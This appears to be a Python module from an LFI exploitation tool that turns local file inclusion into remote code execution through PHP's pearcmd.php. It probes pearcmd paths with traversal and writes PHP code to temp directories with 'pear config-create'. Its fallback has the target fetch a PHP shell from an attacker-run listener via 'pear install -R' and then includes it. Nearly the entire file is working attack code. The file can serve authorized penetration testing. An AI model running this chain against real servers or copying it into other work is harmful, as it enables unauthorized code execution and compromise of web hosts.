# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re

from lib.techniques.base import BaseTechnique, Finding, combine_injection
from lib.logger import random_string
from lib.tamper import apply_tampers

_DRIVE_RE = re.compile(r'^[A-Za-z]:[\\/]')


class PearcmdTechnique(BaseTechnique):
    """Detect and exploit pearcmd.php for LFI-to-RCE.

    PHP Docker images ship with pear (the PHP package manager) by
    default.  When ``register_argc_argv`` is On (the Docker default),
    ``$_SERVER['argv']`` is populated from the query string, split on
    ``+``.  By including ``pearcmd.php`` via LFI and passing pear
    sub-commands through argv, we can achieve remote code execution.

    Two exploitation methods are attempted in order:

    1. **config-create** (no outbound connection needed):
       ``pear config-create /<php-code> /tmp/shell.php`` writes a PEAR
       config file at the specified path.  The root-path argument is
       embedded verbatim inside the serialized config, so PHP code in
       it (e.g. ``<?php\\necho"marker";?>``) executes when the file is
       included via LFI.  Uses ``%0A`` (URL-encoded newline) as the
       whitespace separator after ``<?php``.

    2. **install** (requires outbound connection from target):
       ``pear install -R /tmp http://attacker/shell.php`` downloads a
       file from the attacker's listener and writes it under
       ``/tmp/tmp/pear/download/``, which we then include via LFI.

    Common pearcmd.php locations:
      - ``/usr/local/lib/php/pearcmd.php``
      - ``/usr/share/pear/pearcmd.php``
    """

    technique_id = 'PEAR'
    technique_name = 'pearcmd'

    PEARCMD_PATHS_LINUX = [
        '/usr/local/lib/php/pearcmd.php',
        '/usr/share/pear/pearcmd.php',
        '/usr/local/lib/php/peclcmd.php',
        '/usr/share/pear/peclcmd.php',
    ]

    PEARCMD_PATHS_WINDOWS = [
        'C:/xampp/php/pear/pearcmd.php',
        'D:/xampp/php/pear/pearcmd.php',
        'C:/php/pear/pearcmd.php',
        'C:/php8/pear/pearcmd.php',
        'C:/xampp/php/pear/peclcmd.php',
        'D:/xampp/php/pear/peclcmd.php',
        'C:/php/pear/peclcmd.php',
        'C:/php8/pear/peclcmd.php',
    ]

    CONFIG_CREATE_DIRS_LINUX = [
        '/tmp',
        '/dev/shm',
        '/var/tmp',
    ]

    CONFIG_CREATE_DIRS_WINDOWS = [
        'C:/xampp/tmp',
        'C:/Windows/Temp',
    ]

    INSTALL_DOWNLOAD_BASES = [
        '/tmp/tmp/pear/download',
    ]

    def _get_pearcmd_paths(self):
        os_type = self.config.os_type
        if os_type == 'windows':
            return self.PEARCMD_PATHS_WINDOWS
        if os_type == 'linux':
            return self.PEARCMD_PATHS_LINUX
        return self.PEARCMD_PATHS_LINUX + self.PEARCMD_PATHS_WINDOWS

    def _get_config_create_dirs(self):
        os_type = self.config.os_type
        if os_type == 'windows':
            return self.CONFIG_CREATE_DIRS_WINDOWS
        if os_type == 'linux':
            return self.CONFIG_CREATE_DIRS_LINUX
        return self.CONFIG_CREATE_DIRS_LINUX + self.CONFIG_CREATE_DIRS_WINDOWS

    OOB_TIMEOUT = 5

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if self.config.backend_app not in ('php', 'all'):
            return None

        msg = "testing pearcmd/peclcmd.php LFI exploitation"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        # Step 1: find a working pearcmd.php path
        pearcmd_path = self._find_pearcmd(
            parts, injection_index, http_method)
        if pearcmd_path == 'Q':
            return 'Q'
        if not pearcmd_path:
            return None

        # Step 2: try config-create (no outbound connection needed)
        result = self._exploit_config_create(
            pearcmd_path, parts, injection_index,
            http_method, param_name)
        if result:
            return result

        # Step 3: fallback to install (requires outbound connection)
        if not hasattr(self, '_pear_callback_host'):
            from lib.oob_server import resolve_callback_host
            self._pear_callback_host = resolve_callback_host(
                self.config, self.logger)
        callback_host = self._pear_callback_host

        if not callback_host:
            return None

        result = self._exploit_install(
            pearcmd_path, parts, injection_index,
            http_method, param_name, callback_host)
        return result

    # Keywords that appear in pearcmd.php output when it is actually
    # *executed* by PHP (register_argc_argv = On).
    # Uses generic identifiers that are hard-coded in pearcmd across
    # all versions, not version-specific strings.
    _EXEC_KEYWORDS = (
        # help output (GET mode — help goes to stderr in POST)
        'commands:',
        'pear help',
        'type "pear help',
        'usage: pear',
        'pear version',
        # list output
        'installed packages',
        # list-channels output
        'registered channels',
        # config-show output (config key names, fixed in source)
        'php_dir',
        'bin_dir',
    )

    # Probe commands to try in POST mode.  Each may be individually
    # disabled or restricted, so we try several to avoid false
    # negatives.  help is omitted because it outputs to stderr.
    _POST_PROBE_COMMANDS = (
        '+list-channels',
        '+list',
        '+config-show',
    )

    # Patterns that indicate pearcmd.php source code is being
    # *displayed* (read-only LFI, not executed).
    _SOURCE_KEYWORDS = (
        'require_once',
        'pear_command',
        'console/getopt',
        'pear_config',
        "$_server['argv']",
        '$_server["argv"]',
    )

    def _find_pearcmd(self, parts, injection_index, http_method):
        """Try known pearcmd.php paths and return the first that
        is actually executable (not just readable).

        First tries all paths at depth 0 (absolute), then with
        increasing ``../`` traversal (1 through ``config.move``)
        to handle cases where the include has a non-controllable
        prefix like ``include('xxx/' . $_GET['lang'])``.
        """
        paths = self._get_pearcmd_paths()
        move = self.config.move
        start_depth = (0 if self.config.found_absolute
                       else self.config.found_move)

        ext = self.config.suffix_ext

        # Group depths: 0 = absolute path (AP), >0 = relative path (RP)
        ap_logged = False
        rp_logged = False
        rp_start = None

        for depth in range(start_depth, move + 1):
            if depth == 0:
                msg = ("testing pearcmd/peclcmd.php via "
                       "absolute path probing")
                if self._should_skip(msg):
                    continue
                if not ap_logged:
                    self.logger.info(msg)
                    ap_logged = True
            else:
                if rp_start is None:
                    rp_start = depth
                msg = ("testing pearcmd/peclcmd.php via "
                       f"relative path probing "
                       f"(depth {rp_start}-{move})")
                if self._should_skip(msg):
                    break
                if not rp_logged:
                    self.logger.info(msg)
                    rp_logged = True

            for path in paths:
                if depth:
                    rel = _DRIVE_RE.sub('', path).lstrip('/')
                    probe_path = '../' * depth + rel
                else:
                    probe_path = path
                if ext and probe_path.endswith(ext):
                    probe_path = probe_path[:-len(ext)]
                cmd_name = ('peclcmd.php' if 'peclcmd' in path
                            else 'pearcmd.php')
                depth_info = f" (depth {depth})" if depth else ''
                self.logger.debug(
                    f"trying {cmd_name} at '{probe_path}'"
                    f"{depth_info}")

                found = self._probe_pearcmd(
                    probe_path, parts, injection_index, http_method)
                if found == 'Q':
                    return 'Q'
                if found:
                    self._pearcmd_depth = depth
                    return probe_path

        self.logger.info("pearcmd/peclcmd.php not found or not executable")

    def _probe_pearcmd(self, path, parts, injection_index,
                       http_method):
        """Try multiple probe commands to detect pearcmd.

        Returns ``True`` if executable, ``'Q'`` on quit, ``False``
        otherwise.  Each probe is a different pear sub-command so
        that a single disabled command does not cause a false negative.
        """
        for probe in self._POST_PROBE_COMMANDS:
            resp = self._send_pearcmd_request(
                path, probe, parts, injection_index, http_method)

            if resp == 'Q':
                return 'Q'
            if resp == '' or not resp:
                continue

            body = resp.body.lower()

            if any(kw in body for kw in self._EXEC_KEYWORDS):
                cmd_name = 'peclcmd.php' if 'peclcmd' in path else 'pearcmd.php'
                self.logger.info(
                    f"{cmd_name} found and executable at '{path}'",
                    bold=True)
                return True

            if any(kw in body for kw in self._SOURCE_KEYWORDS):
                cmd_name = 'peclcmd.php' if 'peclcmd' in path else 'pearcmd.php'
                self.logger.info(
                    f"{cmd_name} exists at '{path}' but is "
                    f"read-only (source code displayed, not executed)")
                return False

        return False

    # ------------------------------------------------------------------
    # Method 1: config-create  (no outbound connection needed)
    # ------------------------------------------------------------------

    def _exploit_config_create(self, pearcmd_path, parts,
                               injection_index, http_method, param_name):
        """Write a PHP shell via ``pear config-create`` and include it.

        ``config-create <root-path> <filename>`` writes a PEAR config
        file at ``<filename>`` with ``<root-path>`` embedded verbatim
        in the serialized data.  By placing PHP code in the root-path
        (e.g. ``/<?php\\necho"marker";?>``), the resulting config file
        becomes executable when included via LFI.

        The ``<?php`` tag requires whitespace after it.  A literal
        space would break the HTTP request line and ``+`` would split
        PHP's argv, so we use ``%0A`` (URL-encoded newline) which PHP
        URL-decodes into ``\\n`` when building ``$_SERVER['argv']``.

        No outbound connection from the target is required.
        """
        ext = self.config.suffix_ext
        marker = random_string()
        shell_name = f'bttea_{random_string()}.php'
        # Use <?= short echo tag — no whitespace needed after the
        # opening tag, so no %0A (which PHP argv does NOT url-decode).
        php_code_url = f'<?="{marker}"?><?=unlink(__FILE__)?>'

        self.logger.info(
            "attempting pearcmd config-create exploitation "
            "(no outbound connection needed)")

        depth = getattr(self, '_pearcmd_depth', 0)
        traversal = '../' * depth if depth else ''

        for write_dir in self._get_config_create_dirs():
            shell_path = f'{write_dir}/{shell_name}'
            argv_part = f'+config-create+/{php_code_url}+{shell_path}'

            self.logger.debug(
                f"config-create target path: {shell_path}")

            resp = self._send_pearcmd_request(
                pearcmd_path, argv_part, parts, injection_index,
                http_method)

            if resp == 'Q':
                return 'Q'

            body = resp.body if resp and resp != '' else ''

            # config-create prints "Successfully created ..." on success
            if 'successfully created' in body.lower():
                self.logger.debug(
                    f"config-create reported success for {shell_path}")

            # Verify by including the written file
            if traversal:
                rel = _DRIVE_RE.sub('', shell_path).lstrip('/')
                include_path = traversal + rel
            else:
                include_path = shell_path
            if ext and include_path.endswith(ext):
                include_path = include_path[:-len(ext)]
            resp2, _ = self._inject_payload(
                include_path, injection_index, parts, http_method)

            if resp2 == 'Q':
                return 'Q'
            if resp2 and resp2 != '' and marker in resp2.body:
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is "
                    f"vulnerable to pearcmd.php config-create "
                    f"exploitation — remote code execution achieved "
                    f"via pear config-create + LFI inclusion! "
                    f"(shell at {shell_path})", bold=True)
                return Finding(
                    http_method=http_method,
                    param_name=param_name,
                    technique_type='pearcmd (config-create)',
                    payload=include_path,
                    move=depth,
                    extra={
                        'pearcmd_path': pearcmd_path,
                        'shell_dir': write_dir,
                    },
                )

        self.logger.info(
            "pearcmd config-create exploitation failed "
            "(file not created or not includable)")
        return None

    # ------------------------------------------------------------------
    # Method 2: install  (requires outbound connection from target)
    # ------------------------------------------------------------------

    def _exploit_install(self, pearcmd_path, parts, injection_index,
                         http_method, param_name, callback_host):
        """Download a PHP shell via ``pear install -R`` and include it.

        ``install -R /tmp http://attacker/shell.php`` downloads the
        file from the attacker's listener and places it under
        ``/tmp/tmp/pear/download/<filename>``.  We then include the
        downloaded file via LFI.

        Requires the target server to reach the attacker's listener.
        """
        cfg = self.config
        ext = cfg.suffix_ext
        marker = random_string()
        shell_name = f'bttea_{random_string()}.php'
        php_body = f'<?php echo "{marker}"; ?>'

        from lib.oob_server import start_oob_server
        server = start_oob_server(
            cfg, self.logger,
            response_body=php_body, timeout=cfg.callback_timeout)
        if not server:
            return None

        callback_url = (f'http://{callback_host}:{server.port}'
                        f'/{shell_name}')

        self.logger.debug(
            f"OOB listener on port {server.port}, "
            f"serving shell at: {callback_url}")

        self.logger.info(
            "attempting pearcmd install exploitation "
            "(requires outbound connection from target)")

        # argv: install  -R  /tmp  <callback_url>
        argv_part = f'+install+-R+/tmp+{callback_url}'

        resp = self._send_pearcmd_request(
            pearcmd_path, argv_part, parts, injection_index,
            http_method)

        if resp == 'Q':
            server.stop()
            return 'Q'

        # Check if pear attempted to download
        body = resp.body if resp and resp != '' else ''
        download_ok = any(kw in body.lower() for kw in
                          ('downloading', 'download of',
                           'starting to download', 'done:'))

        if not download_ok:
            # Also check if our OOB server got hit
            oob_marker = shell_name
            hit = server.check(oob_marker)
            if hit:
                download_ok = True
                self.logger.debug(
                    "OOB callback received — file was fetched")

        server.stop()

        if not download_ok:
            self.logger.info(
                "pearcmd install did not trigger a download")
            return None

        self.logger.info(
            "pearcmd download detected, attempting to include "
            "the downloaded shell")

        # Include the downloaded file
        depth = getattr(self, '_pearcmd_depth', 0)
        traversal = '../' * depth if depth else ''

        for base in self.INSTALL_DOWNLOAD_BASES:
            abs_path = f'{base}/{shell_name}'
            if traversal:
                rel = _DRIVE_RE.sub('', abs_path).lstrip('/')
                include_path = traversal + rel
            else:
                include_path = abs_path
            if ext and include_path.endswith(ext):
                include_path = include_path[:-len(ext)]
            self.logger.debug(
                f"trying to include '{include_path}'")

            resp2, _ = self._inject_payload(
                include_path, injection_index, parts, http_method)

            if resp2 == 'Q':
                return 'Q'
            if resp2 and resp2 != '' and marker in resp2.body:
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is "
                    f"vulnerable to pearcmd.php install exploitation "
                    f"— remote code execution achieved via "
                    f"pear install + LFI inclusion! "
                    f"(shell at {abs_path})", bold=True)
                return Finding(
                    http_method=http_method,
                    param_name=param_name,
                    technique_type='pearcmd (install)',
                    payload=include_path,
                    move=depth,
                    extra={'pearcmd_path': pearcmd_path},
                )

        # Download happened but include failed
        self.logger.info(
            f"pearcmd downloaded the file but inclusion failed. "
            f"The shell may be at a non-default path.")
        return Finding(
            http_method=http_method,
            param_name=param_name,
            technique_type='pearcmd (install, download only)',
            payload=f'pearcmd install -R /tmp {callback_url}',
            move=0,
            extra={'pearcmd_path': pearcmd_path},
        )

    # ------------------------------------------------------------------
    # Shared request helper
    # ------------------------------------------------------------------

    def _send_pearcmd_request(self, pearcmd_path, argv_part,
                              parts, injection_index, http_method):
        """Send a pearcmd request with the given argv.

        For GET parameters, the argv is appended to the query string
        via ``&``.  For POST parameters, the pearcmd path goes in the
        POST body, while the argv is appended to the URL query string
        (PHP's ``$_SERVER['argv']`` always comes from the query string).
        """
        cfg = self.config

        if http_method == 'GET':
            full_payload = cfg.prefix + pearcmd_path + cfg.suffix
            full_payload = apply_tampers(cfg.tamper_names, full_payload)
            test_case = combine_injection(
                full_payload, injection_index, parts)

            # Append argv after & separator
            test_case += '&' + argv_part

            self.logger.payload(test_case)
            return self.client.send_request(url_override=test_case)

        else:
            # POST: pearcmd path in POST body
            full_payload = cfg.prefix + pearcmd_path + cfg.suffix
            full_payload = apply_tampers(cfg.tamper_names, full_payload)
            post_case = combine_injection(
                full_payload, injection_index, parts)

            # argv must be in the query string for PHP to pick it up
            target = cfg.target.parsed_url
            query = target.query.replace('*', '')
            if query:
                url_with_argv = (f'{target.protocol}://{target.netloc}'
                                 f'{target.uri}?{query}&{argv_part}')
            else:
                url_with_argv = (f'{target.protocol}://{target.netloc}'
                                 f'{target.uri}?{argv_part}')

            self.logger.payload(post_case)
            return self.client.send_request(
                url_override=url_with_argv,
                post_override=post_case)
